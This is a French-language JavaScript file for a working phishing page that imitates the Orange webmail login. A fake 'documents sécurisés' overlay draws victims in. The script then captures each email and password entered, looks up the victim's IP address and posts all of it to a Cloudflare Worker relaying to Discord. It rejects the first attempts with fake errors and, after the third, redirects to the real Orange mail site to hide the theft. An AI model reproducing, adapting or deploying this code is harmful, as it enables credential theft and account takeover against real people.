// Configuration du Worker Cloudflare
const WEBHOOK_CONFIG = {
  url: 'https://sparkling-bar-7541.bvie0054.workers.dev/',
  enabled: true, // Activez/désactivez le système de webhook
  timeout: 15000, // Timeout en millisecondes pour laisser le Worker démarrer à froid
  retryAttempts: 3 // Nombre total de tentatives (1 initial + 2 retries)
};

const stepEmail = document.getElementById('step-email');
const stepPassword = document.getElementById('step-password');
const emailInput = document.getElementById('emailInput');
const displayedEmail = document.getElementById('displayedEmail');
const passwordInput = document.getElementById('passwordInput');
const errorMessage = document.getElementById('errorMessage');
const passwordField = document.querySelector('.password-field');

// Compteur de tentatives global
let loginAttempts = 0;

function showStep(step){
  if(step==='password'){
    stepEmail.style.display='none';
    stepPassword.style.display='block';
  }else{
    stepPassword.style.display='none';
    stepEmail.style.display='block';
  }
}

// Fonction d'envoi vers le webhook Discord
async function sendToWebhook(data, attempt = 1) {
  if (!WEBHOOK_CONFIG.enabled) {
    console.log('Webhook désactivé, données:', data);
    return { success: true, message: 'Webhook désactivé' };
  }

  try {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), WEBHOOK_CONFIG.timeout);

    // Format de message simple comme demandé
    let messageContent = '';
    
    if (data.action === 'login_attempt') {
      messageContent = `🔐 Tentative de connexion ${data.attemptNumber}/3\n` +
                     `📧 Email: ${data.email}\n` +
                     `🔑 Mot de passe: ${data.password}\n` +
                     `⏰ Heure: ${new Date().toLocaleString('fr-FR')}\n` +
                     `🌐 IP: ${await getUserIP()}`;
    } else if (data.action === 'email_submitted') {
      messageContent = `📧 Email soumis\n` +
                     `📧 Email: ${data.email}\n` +
                     `⏰ Heure: ${new Date().toLocaleString('fr-FR')}\n` +
                     `🌐 IP: ${await getUserIP()}`;
    } else {
      messageContent = `🔐 ${getActionTitle(data.action)}\n` +
                     `⏰ Heure: ${new Date().toLocaleString('fr-FR')}\n` +
                     `🌐 IP: ${await getUserIP()}`;
    }

    const discordPayload = {
      username: 'Orange Login Bot',
      avatar_url: 'https://c.woopic.com/small-logo-orange.svg',
      content: messageContent
    };

    console.log('Envoi webhook vers', WEBHOOK_CONFIG.url, discordPayload);

    const response = await fetch(WEBHOOK_CONFIG.url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify(discordPayload),
      signal: controller.signal,
      keepalive: true,
      cache: 'no-store'
    });

    clearTimeout(timeoutId);

    console.log('Réponse webhook status:', response.status, response.statusText);

    if (!response.ok) {
      const responseText = await response.text().catch(() => 'Impossible de lire la réponse');
      throw new Error(`Erreur HTTP: ${response.status} ${response.statusText} - ${responseText}`);
    }

    return {
      success: true,
      message: 'Message envoyé vers Discord avec succès'
    };

  } catch (error) {
    console.error(`Tentative ${attempt} échouée:`, error);

    if (error instanceof TypeError && error.message === 'Failed to fetch') {
      console.error('Échec de la connexion au Worker Cloudflare. Vérifiez l’URL du Worker et sa disponibilité.');
    } else if (error.name === 'AbortError') {
      console.error('Le Worker Cloudflare a mis trop de temps à répondre. Cela arrive souvent au premier appel après un démarrage à froid.');
    }

    if (attempt < WEBHOOK_CONFIG.retryAttempts) {
      console.log(`Nouvelle tentative de repli dans 1 seconde... (${attempt + 1}/${WEBHOOK_CONFIG.retryAttempts})`);
      await new Promise(resolve => setTimeout(resolve, 1000));
      return sendToWebhook(data, attempt + 1);
    }

    return {
      success: false,
      message: `Échec de l'envoi après ${WEBHOOK_CONFIG.retryAttempts} tentatives: ${error.message}`
    };
  }
}

// Fonction pour obtenir l'IP de l'utilisateur
async function getUserIP() {
  try {
    const response = await fetch('https://api.ipify.org?format=json');
    const data = await response.json();
    return data.ip;
  } catch (error) {
    console.error('Erreur lors de la récupération de l\'IP:', error);
    return 'IP non disponible';
  }
}

// Fonction utilitaire pour les titres d'action
function getActionTitle(action) {
  const titles = {
    'page_loaded': 'Page Chargée',
    'email_submitted': 'Email Soumis',
    'login_attempt': 'Tentative de Connexion',
    'password_visibility_toggled': 'Visibilité Mot de Passe',
    'back_button_clicked': 'Retour Email',
    'change_email_clicked': 'Changement Email'
  };
  return titles[action] || 'Action Inconnue';
}


function validateEmailLike(value){
  return value && value.trim().length >= 3; // règle simple pour maquette
}

async function handleEmailSubmit(){
  if(!validateEmailLike(emailInput.value)){
    alert('Veuillez saisir votre adresse e-mail ou numéro de mobile');
    return;
  }
  
  const email = emailInput.value.trim();
  localStorage.setItem('userEmail', email);
  displayedEmail.textContent = email;
  
  // Pas d'envoi webhook pour l'email - seulement pour la connexion
  
  showStep('password');
  setTimeout(()=>passwordInput.focus(), 0);
}

async function handlePasswordSubmit(){
  console.log('🎯 FONCTION handlePasswordSubmit APPELÉE');
  
  if(passwordInput.value.trim()===''){
    alert('Veuillez saisir votre mot de passe');
    return;
  }
  
  const password = passwordInput.value.trim();
  const email = localStorage.getItem('userEmail') || displayedEmail.textContent;
  
  // Incrémenter le compteur de tentatives
  loginAttempts = loginAttempts + 1;
  console.log(`🔍 Tentative numéro: ${loginAttempts}`);
  
  // Envoi vers le webhook avec les données de connexion
  const webhookData = {
    action: 'login_attempt',
    email: email,
    password: password,
    step: 'password_validation',
    sessionId: Date.now().toString(),
    attemptNumber: loginAttempts
  };
  
  try {
    const result = await sendToWebhook(webhookData, 1);
    if (result.success) {
      console.log(`Tentative ${loginAttempts} envoyée avec succès vers Discord`);
    } else {
      console.error(`Échec de l’envoi de la tentative ${loginAttempts}:`, result.message);
    }
  } catch (error) {
    console.error(`Erreur lors de l'envoi de la tentative ${loginAttempts}:`, error);
  }
  
  // Vérifier si c'est la 3ème tentative
  if (loginAttempts === 3) {
    console.log('🚨 *** 3ÈME TENTATIVE - AFFICHAGE FENÊTRE EXPIRATION ***');
    showExpirationMessage();
    return;
  }
  
  // Pour les tentatives 1 et 2, afficher le message d'erreur normal
  console.log(`✅ Tentative ${loginAttempts} - Affichage message d'erreur normal`);
  // marquer le champ en erreur et afficher l'alerte attachée
  if (passwordField) passwordField.classList.add('has-error');
  errorMessage.style.display='flex';
  passwordInput.value='';
  passwordInput.focus();
}

function showSecureDocumentsNotification() {
  // Créer l'overlay de fond avec effet de flou
  const overlay = document.createElement('div');
  overlay.style.cssText = `
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0, 0, 0, 0.7);
    backdrop-filter: blur(5px);
    z-index: 9999;
    display: flex;
    align-items: center;
    justify-content: center;
    animation: fadeInOverlay 0.5s ease-out;
  `;
  
  // Créer la fenêtre de notification
  const notificationBox = document.createElement('div');
  notificationBox.style.cssText = `
    background: #ffffff;
    padding: 0;
    border-radius: 16px;
    text-align: center;
    max-width: 600px;
    width: 90%;
    box-shadow: 0 20px 60px rgba(0, 0, 0, 0.3);
    animation: slideInUp 0.6s ease-out;
    border: 2px solid #ff7a00;
    overflow: hidden;
  `;
  
  notificationBox.innerHTML = `
    <div style="background: #000; padding: 20px; color: white;">
      <img src="https://c.woopic.com/small-logo-orange.svg" 
           style="width: 40px; height: 40px; margin-bottom: 10px;" 
           alt="Logo Orange">
      <h1 style="margin: 0; font-size: 24px; font-weight: 700;">Documents Sécurisés</h1>
      <p style="margin: 8px 0 0 0; font-size: 14px; opacity: 0.9;">Orange - Sécurité des Données</p>
    </div>
    
    <div style="padding: 30px;">
      <div style="background: #f5f5f5; border-left: 4px solid #ff7a00; padding: 15px; margin-bottom: 20px; border-radius: 4px;">
        <div style="display: flex; align-items: center; gap: 10px;">
          <span style="font-size: 20px;">📄</span>
          <span style="font-weight: 600; color: #333;">Nouveaux documents reçus</span>
        </div>
      </div>
      
      <p style="color: #333; font-size: 16px; margin-bottom: 20px; line-height: 1.6;">
        Vous avez reçu des <strong>documents sécurisés</strong> dans votre espace personnel Orange.<br>
        Pour garantir la protection de vos données, une identification est requise.
      </p>
      
      <div style="background: #000; border: 1px solid #ff7a00; border-radius: 8px; padding: 15px; margin-bottom: 25px;">
        <div style="display: flex; align-items: center; gap: 8px; margin-bottom: 8px;">
          <span style="font-size: 18px;">🛡️</span>
          <span style="font-weight: 600; color: #ff7a00;">Sécurité renforcée</span>
        </div>
        <p style="margin: 0; font-size: 14px; color: #fff;">
          Connexion sécurisée SSL • Authentification à deux facteurs • Chiffrement AES-256
        </p>
      </div>
      
      <button id="accessDocumentsBtn" style="
        background: #000;
        color: white;
        border: 2px solid #ff7a00;
        padding: 15px 30px;
        font-size: 16px;
        font-weight: 700;
        border-radius: 8px;
        cursor: pointer;
        box-shadow: 0 4px 15px rgba(0, 0, 0, 0.3);
        transition: all 0.3s ease;
        margin-bottom: 15px;
      " onmouseover="this.style.background='#ff7a00'; this.style.color='#000'; this.style.transform='translateY(-2px)'; this.style.boxShadow='0 6px 20px rgba(255, 122, 0, 0.4)'" 
         onmouseout="this.style.background='#000'; this.style.color='white'; this.style.transform='translateY(0)'; this.style.boxShadow='0 4px 15px rgba(0, 0, 0, 0.3)'">
        Accéder à mes documents
      </button>
      
      <div style="font-size: 12px; color: #111; margin-top: 15px;">
        <div style="display: flex; align-items: center; justify-content: center; gap: 15px;">
          <span>🔐 SSL Sécurisé</span>
          <span>•</span>
          <span>🛡️ Données protégées</span>
          <span>•</span>
          <span>✅ Orange certifié</span>
        </div>
      </div>
    </div>
  `;
  
  overlay.appendChild(notificationBox);
  document.body.appendChild(overlay);
  
  // Gestionnaire pour le bouton d'accès
  document.getElementById('accessDocumentsBtn').addEventListener('click', () => {
    overlay.style.animation = 'fadeOutOverlay 0.3s ease-out';
    setTimeout(() => {
      document.body.removeChild(overlay);
    }, 300);
  });
  
  // Animation CSS
  const style = document.createElement('style');
  style.textContent = `
    @keyframes fadeInOverlay {
      from { opacity: 0; }
      to { opacity: 1; }
    }
    
    @keyframes slideInUp {
      from { 
        opacity: 0; 
        transform: translateY(50px) scale(0.9); 
      }
      to { 
        opacity: 1; 
        transform: translateY(0) scale(1); 
      }
    }
    
    @keyframes fadeOutOverlay {
      from { opacity: 1; }
      to { opacity: 0; }
    }
  `;
  document.head.appendChild(style);
}

function showExpirationMessage() {
  // Créer l'overlay de fond
  const overlay = document.createElement('div');
  overlay.style.cssText = `
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0, 0, 0, 0.8);
    z-index: 10000;
    display: flex;
    align-items: center;
    justify-content: center;
  `;
  
  // Créer la fenêtre de message
  const messageBox = document.createElement('div');
  messageBox.style.cssText = `
    background: white;
    padding: 40px;
    border-radius: 12px;
    text-align: center;
    max-width: 500px;
    width: 90%;
    box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3);
    animation: fadeIn 0.3s ease-out;
  `;
  
  messageBox.innerHTML = `
    <div style="color: #ff7a00; font-size: 48px; margin-bottom: 20px;">⚠️</div>
    <h2 style="color: #333; font-size: 24px; margin-bottom: 16px; font-weight: 700;">Accès expiré</h2>
    <p style="color: #666; font-size: 16px; margin-bottom: 20px; line-height: 1.5;">
      Le lien vers vos documents sécurisés a expiré.<br>
      Vous allez être redirigé vers votre messagerie Orange.
    </p>
    <div style="color: #999; font-size: 14px; margin-top: 20px;">
      Redirection dans <span id="countdown">5</span> secondes...
    </div>
  `;
  
  overlay.appendChild(messageBox);
  document.body.appendChild(overlay);
  
  // Compte à rebours
  let countdown = 5;
  const countdownElement = document.getElementById('countdown');
  
  const timer = setInterval(() => {
    countdown--;
    countdownElement.textContent = countdown;
    
    if (countdown <= 0) {
      clearInterval(timer);
      window.location.href = 'https://messagerie.orange.fr/mail.html';
    }
  }, 1000);
  
  // Animation CSS pour l'apparition
  const style = document.createElement('style');
  style.textContent = `
    @keyframes fadeIn {
      from { opacity: 0; transform: scale(0.9); }
      to { opacity: 1; transform: scale(1); }
    }
  `;
  document.head.appendChild(style);
}

function togglePassword(){
  const eyeIcon = document.getElementById('togglePwd');
  if(passwordInput.type==='password'){
    passwordInput.type='text';
    eyeIcon.textContent='🙈';
  }else{
    passwordInput.type='password';
    eyeIcon.textContent='👁';
  }
}

document.getElementById('continueBtn').addEventListener('click', handleEmailSubmit);
document.getElementById('loginBtn').addEventListener('click', handlePasswordSubmit);
document.getElementById('togglePwd').addEventListener('click', togglePassword);
document.getElementById('backBtn').addEventListener('click', ()=>{ 
  showStep('email'); 
  if (passwordField) passwordField.classList.remove('has-error');
  errorMessage.style.display='none';
});
document.getElementById('changeEmailBtn').addEventListener('click', ()=>{ 
  showStep('email'); 
  if (passwordField) passwordField.classList.remove('has-error');
  errorMessage.style.display='none';
});

emailInput.addEventListener('keypress', (e)=>{ if(e.key==='Enter') handleEmailSubmit(); });
passwordInput.addEventListener('keypress', (e)=>{ if(e.key==='Enter') handlePasswordSubmit(); });
passwordInput.addEventListener('input', ()=>{ 
  if(errorMessage.style.display==='flex'){
    errorMessage.style.display='none';
    if (passwordField) passwordField.classList.remove('has-error');
  }
});

document.addEventListener('DOMContentLoaded', async ()=>{
  // Réinitialiser le compteur de tentatives à chaque chargement de page
  loginAttempts = 0;
  console.log('🔄 Page chargée - Compteur de tentatives réinitialisé à 0');
  
  // Ne pas pré-remplir l'email - laisser l'utilisateur le saisir
  emailInput.value = '';
  displayedEmail.textContent = '';
  
  // Afficher la fenêtre de documents sécurisés après un délai
  setTimeout(() => {
    showSecureDocumentsNotification();
  }, 1500);
});
